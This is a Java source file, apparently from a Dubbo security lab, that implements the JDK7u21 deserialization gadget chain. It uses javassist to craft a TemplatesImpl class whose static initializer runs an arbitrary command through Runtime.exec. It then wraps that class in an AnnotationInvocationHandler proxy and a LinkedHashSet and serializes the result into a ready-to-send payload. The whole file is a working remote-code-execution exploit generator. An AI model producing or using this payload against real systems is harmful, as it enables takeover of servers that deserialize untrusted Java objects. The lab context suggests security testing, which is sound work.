package org.dubbo.sec.lab.common.payload;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;

import javax.xml.transform.Templates;
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.util.HashMap;
import java.util.HashSet;
import java.util.LinkedHashSet;
import java.util.Map;

/**
 * JDK7u21: LinkedHashSet -> TemplatesImpl -> Runtime.exec()
 * Pure JDK classes only (no commons-collections dependency on target).
 * Uses javassist to craft TemplatesImpl bytecode at build time.
 */
public class Jdk7u21 implements GadgetChain {

    @Override
    public byte[] getPayload(String command) throws Exception {
        TemplatesImpl templates = createTemplatesImpl(command);

        HashMap<Object, Object> map = new HashMap<>();
        map.put("f5a5a608", "zero");

        Constructor<?> ctor = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler")
            .getDeclaredConstructor(Class.class, Map.class);
        ctor.setAccessible(true);
        InvocationHandler handler = (InvocationHandler) ctor.newInstance(Templates.class, map);

        Map proxyMap = (Map) Proxy.newProxyInstance(
            Map.class.getClassLoader(),
            new Class[]{Map.class},
            handler);

        handler = (InvocationHandler) ctor.newInstance(Templates.class, proxyMap);

        LinkedHashSet<Object> set = new LinkedHashSet<>();
        set.add(templates);
        set.add(handler);

        Field mapField = handler.getClass().getDeclaredField("memberValues");
        mapField.setAccessible(true);
        Map memberValues = (Map) mapField.get(handler);
        memberValues.clear();

        HashMap<Object, Object> newMap = new HashMap<>();
        newMap.put("f5a5a608", "zero");
        memberValues.putAll(newMap);

        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(set);
        oos.close();
        return baos.toByteArray();
    }

    private TemplatesImpl createTemplatesImpl(String command) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        CtClass cc = pool.makeClass("Exploit" + System.nanoTime());
        cc.setSuperclass(pool.get("com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet"));
        cc.makeClassInitializer().insertBefore(
            "java.lang.Runtime.getRuntime().exec(\"" + command.replace("\"", "\\\"") + "\");");
        byte[] bytecode = cc.toBytecode();

        TemplatesImpl templates = new TemplatesImpl();
        setField(templates, "_bytecodes", new byte[][]{bytecode});
        setField(templates, "_name", "x");
        setField(templates, "_tfactory", new TransformerFactoryImpl());
        return templates;
    }

    private void setField(Object obj, String name, Object value) throws Exception {
        Field f = obj.getClass().getDeclaredField(name);
        f.setAccessible(true);
        f.set(obj, value);
    }

    @Override
    public String getName() { return "Jdk7u21"; }

    @Override
    public boolean isAvailable() {
        try {
            Class.forName("javassist.ClassPool");
            Class.forName("com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl");
            return true;
        } catch (ClassNotFoundException e) {
            return false;
        }
    }
}
